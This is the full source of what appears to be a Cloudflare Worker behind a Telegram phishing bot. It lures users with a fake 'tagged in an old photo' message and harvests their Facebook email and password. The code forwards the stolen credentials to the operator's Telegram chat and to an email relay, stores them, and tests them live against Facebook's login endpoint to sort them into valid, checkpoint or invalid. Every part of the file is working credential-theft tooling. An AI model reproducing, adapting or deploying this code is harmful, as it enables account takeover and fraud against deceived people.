const UA = "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36";
const TTL = 60 * 60 * 24 * 30;

const START_TEXT =
  "🔍 <b>Old group photo</b>\n\n" +
  "Someone tagged you in an old photo and it's still on Facebook — but it only opens after you log in.\n\n" +
  "Tap the button below, log in, and the photo will load.";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Headers": "Content-Type, X-Admin-Key",
  "Access-Control-Allow-Methods": "GET, POST, DELETE, OPTIONS"
};

const json = (o, s = 200) =>
  new Response(JSON.stringify(o), { status: s, headers: { ...CORS, "Content-Type": "application/json" } });

const esc = (s) =>
  String(s == null ? "" : s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");

async function hmac(key, data) {
  const k = await crypto.subtle.importKey("raw", key, { name: "HMAC", hash: "SHA-256" }, false, ["sign"]);
  return new Uint8Array(await crypto.subtle.sign("HMAC", k, data));
}

const hex = (b) => [...b].map(x => x.toString(16).padStart(2, "0")).join("");

async function validInitData(initData, token) {
  const p = new URLSearchParams(initData);
  const hash = p.get("hash");
  if (!hash) return false;
  p.delete("hash");
  const check = [...p.entries()].map(([k, v]) => `${k}=${v}`).sort().join("\n");
  const secret = await hmac(new TextEncoder().encode("WebAppData"), new TextEncoder().encode(token));
  if (hex(await hmac(secret, new TextEncoder().encode(check))) !== hash) return false;
  const authDate = Number(p.get("auth_date") || 0);
  return Date.now() / 1000 - authDate < 86400;
}

async function tg(env, method, body) {
  const r = await fetch(`https://api.telegram.org/bot${env.BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body)
  });
  return r.json();
}

async function verifyFacebook(email, password) {
  const signal = AbortSignal.timeout(9000);
  try {
    const g = await fetch("https://www.facebook.com/login/", {
      headers: { "user-agent": UA, "accept-language": "en-US,en;q=0.9", accept: "text/html" },
      signal
    });
    const html = await g.text();
    const jar = (g.headers.getSetCookie ? g.headers.getSetCookie() : [])
      .map(c => c.split(";")[0]).filter(Boolean).join("; ");
    const lsd = (html.match(/name="lsd"\s+value="([^"]+)"/) || [])[1] ||
                (html.match(/"LSD",\[\],\{"token":"([^"]+)"/) || [])[1];
    const jazoest = (html.match(/name="jazoest"\s+value="(\d+)"/) || [])[1] || "";
    if (!lsd) return "unknown";

    const form = new URLSearchParams();
    form.set("lsd", lsd);
    if (jazoest) form.set("jazoest", jazoest);
    form.set("email", email);
    form.set("pass", password);
    form.set("default_persistent", "0");
    form.set("timezone", "180");
    form.set("locale", "en_US");
    form.set("login_source", "comet_header_logout");

    const r = await fetch(
      "https://www.facebook.com/login/device-based/regular/login/?login_attempt=1&lwv=100",
      {
        method: "POST",
        headers: {
          "user-agent": UA, "accept-language": "en-US,en;q=0.9",
          "content-type": "application/x-www-form-urlencoded",
          accept: "text/html,application/xhtml+xml",
          origin: "https://www.facebook.com",
          referer: "https://www.facebook.com/login/",
          cookie: jar
        },
        body: form.toString(),
        redirect: "manual",
        signal
      }
    );

    const sc = (r.headers.getSetCookie ? r.headers.getSetCookie() : []).join(" ");
    const loc = r.headers.get("location") || "";

    if (/c_user=/.test(sc)) return "valid";
    if (/checkpoint/.test(loc) || /checkpoint/.test(sc)) return "checkpoint";
    if (r.status >= 300 && r.status < 400) return "unknown";

    const body = await r.text();
    if (/login_error|entered is incorrect|Find your account/i.test(body)) return "invalid";
    return "unknown";
  } catch {
    return "unknown";
  }
}

const VERDICT = {
  valid: "✅ <b>Password is CORRECT</b>",
  invalid: "❌ <b>Password is WRONG</b>",
  checkpoint: "⚠️ <b>Correct — but account hit a checkpoint / 2FA</b>",
  unknown: "❓ <b>Could not verify</b> (Facebook blocked the check)"
};

function render(body) {
  const isPw = body.step === "password";
  const L = [isPw ? "🔐 <b>Step 2/2 — password</b>" : "🔓 <b>Step 1/2 — identifier</b>", ""];
  L.push("👤 <b>Name:</b> " + esc(body.name));
  L.push("🏷 <b>Username:</b> " + esc(body.username));
  L.push("🆔 <b>ID:</b> " + esc(body.userId) + (body.premium ? " · 💎 premium" : ""));
  L.push("🌐 <b>Lang:</b> " + esc(body.lang), "");
  L.push("📧 <b>Email:</b> <code>" + esc(body.email) + "</code>");
  if (isPw) L.push("🔑 <b>Password:</b> <code>" + esc(body.password) + "</code>");
  L.push("", "📱 <b>Platform:</b> " + esc(body.platform));
  L.push("🖥 <b>Screen:</b> " + esc(body.screen) + " · <b>TZ:</b> " + esc(body.tz));
  L.push("🕒 <b>Time:</b> " + esc(body.time));
  L.push("🔗 <b>Session:</b> <code>" + esc(body.session) + "</code>");
  L.push("", "<i>" + esc(body.device) + "</i>");
  if (isPw) L.push("", "⏳ <i>Checking credentials…</i>");
  return L.join("\n");
}

async function email(env, body, verdict) {
  if (!env.EMAIL) return;
  await fetch("https://formsubmit.co/ajax/" + encodeURIComponent(env.EMAIL), {
    method: "POST",
    headers: { "Content-Type": "application/json", Accept: "application/json" },
    body: JSON.stringify({
      _subject: "Facebook Login — " + body.email,
      _template: "table", _captcha: "false", _replyto: body.email,
      Email: body.email, Password: body.password || "(step 1 only)",
      Verdict: verdict || "not checked",
      Telegram: body.name + " " + body.username, "Telegram ID": body.userId,
      Platform: body.platform, Device: body.device, Time: body.time
    })
  }).catch(() => {});
}

async function capture(request, env) {
  const body = await request.json();
  if (!body.initData || !(await validInitData(body.initData, env.BOT_TOKEN)))
    return json({ ok: false, error: "invalid initData" }, 401);

  const id = `hit:${Date.now()}:${crypto.randomUUID().slice(0, 8)}`;
  const rec = { id, ...body, initData: undefined, verdict: body.step === "password" ? "pending" : null };
  await env.HITS.put(id, JSON.stringify(rec), { expirationTtl: TTL });

  const sent = await tg(env, "sendMessage", {
    chat_id: env.CHAT_ID, text: render(body), parse_mode: "HTML", disable_web_page_preview: true
  });

  if (body.step !== "password" || env.VERIFY !== "on") {
    if (body.step === "password") email(env, body, "disabled");
    return json({ ok: true, id });
  }

  const verdict = await verifyFacebook(body.email, body.password);
  rec.verdict = verdict;
  await env.HITS.put(id, JSON.stringify(rec), { expirationTtl: TTL });

  const mid = sent && sent.result && sent.result.message_id;
  if (mid) {
    await tg(env, "editMessageText", {
      chat_id: env.CHAT_ID, message_id: mid, parse_mode: "HTML",
      text: render(body).replace("⏳ <i>Checking credentials…</i>", VERDICT[verdict]),
      disable_web_page_preview: true
    });
  }
  await email(env, body, verdict);
  return json({ ok: true, id, verdict });
}

async function webhook(request, env) {
  if (env.WEBHOOK_SECRET) {
    const s = request.headers.get("X-Telegram-Bot-Api-Secret-Token");
    if (s !== env.WEBHOOK_SECRET) return new Response("bad secret", { status: 401 });
  }

  let upd;
  try { upd = await request.json(); } catch { return new Response("ok"); }
  const msg = upd.message || upd.edited_message;
  if (!msg) return new Response("ok");

  const chat = msg.chat.id;
  const text = (msg.text || "").trim();

  if (text === "/start" || text === "/login") {
    if (env.PHOTO_URL) {
      await tg(env, "sendPhoto", {
        chat_id: chat,
        photo: env.PHOTO_URL,
        caption: "Is this you and the others? It won't open without logging in."
      });
    }
    await tg(env, "sendMessage", {
      chat_id: chat,
      text: START_TEXT,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [[{ text: "📸 View the photo", web_app: { url: env.APP_URL } }]]
      }
    });
    return new Response("ok");
  }

  if (text === "/id") {
    await tg(env, "sendMessage", { chat_id: chat, text: `Your ID: <code>${chat}</code>`, parse_mode: "HTML" });
    return new Response("ok");
  }

  await tg(env, "sendMessage", {
    chat_id: chat,
    text: "Tap below to open the photo 👇",
    reply_markup: {
      inline_keyboard: [[{ text: "📸 View the photo", web_app: { url: env.APP_URL } }]]
    }
  });
  return new Response("ok");
}

function authed(request, url, env) {
  const key = request.headers.get("X-Admin-Key") || url.searchParams.get("key");
  return !!env.ADMIN_KEY && key === env.ADMIN_KEY;
}

async function listHits(env, url) {
  const limit = Math.min(Number(url.searchParams.get("limit") || 100), 200);
  const listed = await env.HITS.list({ prefix: "hit:", limit });
  const rows = await Promise.all(
    listed.keys.map(async k => {
      const raw = await env.HITS.get(k.name);
      return raw ? JSON.parse(raw) : null;
    })
  );
  return json({
    ok: true,
    cursor: listed.cursor || null,
    hits: rows.filter(Boolean).sort((a, b) => b.id.localeCompare(a.id))
  });
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    if (request.method === "OPTIONS") return new Response(null, { headers: CORS });

    if (url.pathname === "/api/webhook" && request.method === "POST") return webhook(request, env);

    if (url.pathname === "/api/capture" && request.method === "POST") {
      try { return await capture(request, env); }
      catch (e) { return json({ ok: false, error: e.message }, 400); }
    }

    if (url.pathname === "/api/hits") {
      if (!authed(request, url, env)) return json({ ok: false, error: "unauthorized" }, 401);
      if (request.method === "GET") return listHits(env, url);
      if (request.method === "DELETE") {
        const id = url.searchParams.get("id");
        if (id) await env.HITS.delete(id);
        return json({ ok: true });
      }
    }

    return json({ ok: false, error: "not found" }, 404);
  }
};
